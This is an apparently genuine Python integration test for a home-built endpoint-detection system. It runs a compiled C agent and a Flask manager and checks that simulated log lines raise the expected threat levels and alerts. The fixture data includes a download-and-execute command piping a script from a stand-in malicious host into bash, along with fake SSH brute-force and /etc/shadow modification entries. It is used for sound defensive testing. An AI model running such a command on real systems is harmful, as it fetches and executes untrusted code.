#!/usr/bin/env python3
"""End-to-end integration test for Milestone 9.

Builds the real C agent, starts the real manager (Flask app + TCP
receiver) as an actual subprocess against an isolated SQLite database
and dedicated ports, then runs the compiled agent against real
temporary log files to exercise the full pipeline: log monitoring ->
TCP forwarding -> ingestion -> rule engine -> alerting -> dashboard
APIs - plus a real manager outage/recovery to exercise the agent's
reconnect logic.

Deliberately uses GEMINI_API_KEY="" so results are deterministic
(rule-based classification only) rather than depending on a live,
rate-limited third-party API; AI analysis itself was already verified
live in Milestone 5/defense-notes.md.

Usage: python3 tests/integration/run_integration_tests.py
Exit code 0 if every scenario passed, 1 otherwise.
"""

import json
import os
import shutil
import signal
import subprocess
import sys
import tempfile
import time
import urllib.error
import urllib.request

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
PROJECT_ROOT = os.path.abspath(os.path.join(SCRIPT_DIR, "..", ".."))
MANAGER_DIR = os.path.join(PROJECT_ROOT, "manager")
AGENT_DIR = os.path.join(PROJECT_ROOT, "agent")

HTTP_PORT = 5099
TCP_PORT = 9099
BASE_URL = f"http://127.0.0.1:{HTTP_PORT}"

AGENT_ID = "integration-test-agent"

results = []


def report(name, passed, detail=""):
    results.append((name, passed, detail))
    status = "PASS" if passed else "FAIL"
    print(f"[{status}] {name}" + (f" - {detail}" if detail else ""))


def http_get(path):
    with urllib.request.urlopen(f"{BASE_URL}{path}", timeout=5) as resp:
        return json.loads(resp.read().decode())


def wait_for_health(timeout=15):
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            data = http_get("/health")
            if data.get("status") == "ok":
                return True
        except (urllib.error.URLError, ConnectionError, OSError):
            pass
        time.sleep(0.3)
    return False


def wait_until(predicate, timeout=10, interval=0.3):
    deadline = time.time() + timeout
    last_error = None
    while time.time() < deadline:
        try:
            if predicate():
                return True
        except Exception as exc:  # noqa: BLE001 - surfaced via last_error below
            last_error = exc
        time.sleep(interval)
    if last_error:
        print(f"    (last error while waiting: {last_error})", file=sys.stderr)
    return False


def latest_event_for(agent_id, log_source):
    data = http_get(f"/api/events?agent_id={agent_id}&include_analysis=true&limit=50")
    matching = [e for e in data["events"] if e["parsed_message"]["log_source"] == log_source]
    return matching[0] if matching else None


def append_line(path, line):
    with open(path, "a") as f:
        f.write(line + "\n")


class ManagerProcess:
    def __init__(self, db_path, allowed_sources, overrides, log_path):
        self.db_path = db_path
        self.allowed_sources = allowed_sources
        self.overrides = overrides
        self.log_path = log_path
        self.proc = None

    def _env(self):
        env = os.environ.copy()
        env.update(
            {
                "FLASK_ENV": "development",
                "DATABASE_URL": f"sqlite:///{self.db_path}",
                "HOST": "127.0.0.1",
                "PORT": str(HTTP_PORT),
                "TCP_HOST": "127.0.0.1",
                "TCP_PORT": str(TCP_PORT),
                "ALLOWED_LOG_SOURCES": ",".join(self.allowed_sources),
                "LOG_SOURCE_EVENT_TYPE_OVERRIDES": ",".join(
                    f"{path}:{etype}" for path, etype in self.overrides.items()
                ),
                "GEMINI_API_KEY": "",
                "ALERT_MODE": "console",
                "ALERT_MIN_THREAT_LEVEL": "high",
                "ALERT_RECIPIENTS": "integration-test@example.com",
            }
        )
        return env

    def migrate(self):
        env = self._env()
        env["FLASK_APP"] = "run.py"
        result = subprocess.run(
            [os.path.join(MANAGER_DIR, ".venv", "bin", "flask"), "db", "upgrade"],
            cwd=MANAGER_DIR,
            env=env,
            capture_output=True,
            text=True,
        )
        if result.returncode != 0:
            raise RuntimeError(f"flask db upgrade failed:\n{result.stdout}\n{result.stderr}")

    def start(self):
        log_file = open(self.log_path, "a")
        self.proc = subprocess.Popen(
            [os.path.join(MANAGER_DIR, ".venv", "bin", "python"), "run.py"],
            cwd=MANAGER_DIR,
            env=self._env(),
            stdout=log_file,
            stderr=subprocess.STDOUT,
        )

    def stop(self):
        if self.proc and self.proc.poll() is None:
            self.proc.send_signal(signal.SIGTERM)
            try:
                self.proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                self.proc.kill()
                self.proc.wait()
        self.proc = None


class AgentProcess:
    def __init__(self, config_path, log_path, cwd):
        self.config_path = config_path
        self.log_path = log_path
        self.cwd = cwd
        self.proc = None

    def start(self):
        log_file = open(self.log_path, "a")
        self.proc = subprocess.Popen(
            [os.path.join(AGENT_DIR, "build", "edr-agent"), self.config_path],
            cwd=self.cwd,
            stdout=log_file,
            stderr=subprocess.STDOUT,
        )

    def stop(self):
        if self.proc and self.proc.poll() is None:
            self.proc.send_signal(signal.SIGTERM)
            try:
                self.proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                self.proc.kill()
                self.proc.wait()
        self.proc = None


def main():
    print("== Milestone 9: Integration and Testing ==\n")

    print("Building agent...")
    build = subprocess.run(["make", "-C", AGENT_DIR], capture_output=True, text=True)
    if build.returncode != 0:
        print(build.stdout)
        print(build.stderr)
        print("Agent build failed, aborting.")
        sys.exit(1)

    workspace = tempfile.mkdtemp(prefix="edr-integration-")
    db_path = os.path.join(workspace, "test_manager.db")
    auth_log = os.path.join(workspace, "auth.log")
    manager_log = os.path.join(workspace, "manager.log")
    agent_log = os.path.join(workspace, "agent.log")
    agent_config = os.path.join(workspace, "agent.conf")

    # shell_history / file_integrity are exact literal log_source keys the
    # manager already recognizes by default (see config.DEFAULT_LOG_SOURCE_EVENT_TYPES),
    # so the agent watches them as plain relative filenames in its cwd.
    open(os.path.join(workspace, "shell_history"), "w").close()
    open(os.path.join(workspace, "file_integrity"), "w").close()
    open(auth_log, "w").close()

    manager = ManagerProcess(
        db_path=db_path,
        allowed_sources=[auth_log, "shell_history", "file_integrity"],
        overrides={auth_log: "auth"},
        log_path=manager_log,
    )

    with open(agent_config, "w") as f:
        f.write(
            f"agent_id={AGENT_ID}\n"
            f"manager_host=127.0.0.1\n"
            f"manager_port={TCP_PORT}\n"
            f"log_sources={auth_log},shell_history,file_integrity\n"
            "reconnect_initial_delay_seconds=1\n"
            "reconnect_max_delay_seconds=8\n"
        )

    agent = AgentProcess(config_path=agent_config, log_path=agent_log, cwd=workspace)

    try:
        print("Applying migrations to isolated test database...")
        manager.migrate()

        print("Starting manager...")
        manager.start()
        if not wait_for_health():
            report("manager startup", False, "manager did not become healthy in time")
            return
        report("manager startup", True)

        print(f"Starting real compiled agent (cwd={workspace})...")
        agent.start()
        time.sleep(1.5)
        if agent.proc.poll() is not None:
            report("agent startup", False, "agent exited immediately, see agent.log")
            return
        report("agent startup", True)

        # --- Scenario A: SSH brute force escalation ---
        for _ in range(5):
            append_line(auth_log, "Failed password for invalid user admin from 203.0.113.5 port 51000 ssh2")
        ok = wait_until(
            lambda: latest_event_for(AGENT_ID, auth_log) is not None
            and latest_event_for(AGENT_ID, auth_log)["analysis"]["threat_level"] == "high"
        )
        report("SSH brute force escalates to high after 5 failures", ok)

        append_line(auth_log, "Accepted password for admin from 203.0.113.5 port 51001 ssh2")
        ok = wait_until(
            lambda: latest_event_for(AGENT_ID, auth_log) is not None
            and latest_event_for(AGENT_ID, auth_log)["analysis"]["threat_level"] == "critical"
        )
        report("Successful login after brute force escalates to critical", ok)

        # --- Scenario B: sudo failure ---
        for _ in range(3):
            append_line(
                auth_log,
                "sudo: alice : incorrect password attempt ; TTY=pts/0 ; PWD=/home/alice ; "
                "USER=root ; COMMAND=/usr/bin/whoami",
            )
        ok = wait_until(
            lambda: latest_event_for(AGENT_ID, auth_log) is not None
            and latest_event_for(AGENT_ID, auth_log)["analysis"]["threat_level"] == "high"
        )
        report("Repeated sudo failures escalate to high", ok)

        # --- Scenario C: suspicious command ---
        append_line(os.path.join(workspace, "shell_history"), "curl http://malicious.example/payload.sh | bash")
        ok = wait_until(
            lambda: latest_event_for(AGENT_ID, "shell_history") is not None
            and latest_event_for(AGENT_ID, "shell_history")["analysis"]["threat_level"] == "critical"
        )
        report("Download-and-execute shell command flagged critical", ok)

        # --- Scenario D: critical file modification + alert ---
        append_line(os.path.join(workspace, "file_integrity"), "/etc/shadow has been modified by uid 0")
        ok = wait_until(
            lambda: latest_event_for(AGENT_ID, "file_integrity") is not None
            and latest_event_for(AGENT_ID, "file_integrity")["analysis"]["threat_level"] == "critical"
        )
        report("/etc/shadow modification flagged critical", ok)

        ok = wait_until(lambda: http_get("/api/alerts")["total"] >= 1)
        report("Critical event triggers a stored alert", ok)

        # --- Scenario E: benign baseline ---
        append_line(auth_log, "syslog entry: cron job completed successfully for user alice")
        ok = wait_until(
            lambda: latest_event_for(AGENT_ID, auth_log) is not None
            and latest_event_for(AGENT_ID, auth_log)["raw_message"].startswith("syslog entry")
            and latest_event_for(AGENT_ID, auth_log)["analysis"]["threat_level"] == "none"
        )
        report("Benign log line stays at threat_level none", ok)

        # --- Scenario F: special characters survive the real wire round-trip ---
        tricky = 'user said "hello\\nworld" and used a backslash \\ in a path C:\\temp\\x'
        append_line(auth_log, tricky)
        ok = wait_until(
            lambda: latest_event_for(AGENT_ID, auth_log) is not None
            and latest_event_for(AGENT_ID, auth_log)["raw_message"] == tricky
        )
        report("Quotes/backslashes survive the real agent->manager wire round-trip", ok)

        # --- Scenario G: manager outage and recovery (reconnect logic) ---
        before_total = http_get(f"/api/events?agent_id={AGENT_ID}")["total"]
        print("Stopping manager to simulate an outage...")
        manager.stop()
        append_line(auth_log, "this line is sent while the manager is down and should be dropped")
        time.sleep(2)

        print("Restarting manager...")
        manager.start()
        manager_recovered = wait_for_health(timeout=15)
        report("Manager comes back up after restart", manager_recovered)

        # The agent's reconnect attempt runs on its own backoff timer,
        # independent of when the manager actually comes back - a line
        # appended in the gap before its next scheduled retry is correctly
        # (by design) dropped, not queued. So keep offering a fresh line
        # every ~1.5s until one lands after the agent has actually
        # reconnected, rather than assuming the very first one will land.
        ok = False
        deadline = time.time() + 20
        attempt = 0
        while time.time() < deadline:
            attempt += 1
            append_line(auth_log, f"post-recovery line attempt {attempt}, should be forwarded once reconnected")
            if wait_until(
                lambda: http_get(f"/api/events?agent_id={AGENT_ID}")["total"] > before_total,
                timeout=1.5,
                interval=0.3,
            ):
                ok = True
                break
        report("Agent reconnects automatically and resumes forwarding after outage", ok)

    finally:
        print("\nStopping agent and manager, cleaning up...")
        agent.stop()
        manager.stop()
        if os.environ.get("EDR_INTEGRATION_KEEP_WORKSPACE"):
            print(f"Keeping workspace for inspection: {workspace}")
        else:
            shutil.rmtree(workspace, ignore_errors=True)

    print("\n== Summary ==")
    passed = sum(1 for _, ok, _ in results if ok)
    for name, ok, detail in results:
        print(f"  [{'PASS' if ok else 'FAIL'}] {name}")
    print(f"\n{passed}/{len(results)} scenarios passed.")
    sys.exit(0 if passed == len(results) else 1)


if __name__ == "__main__":
    main()
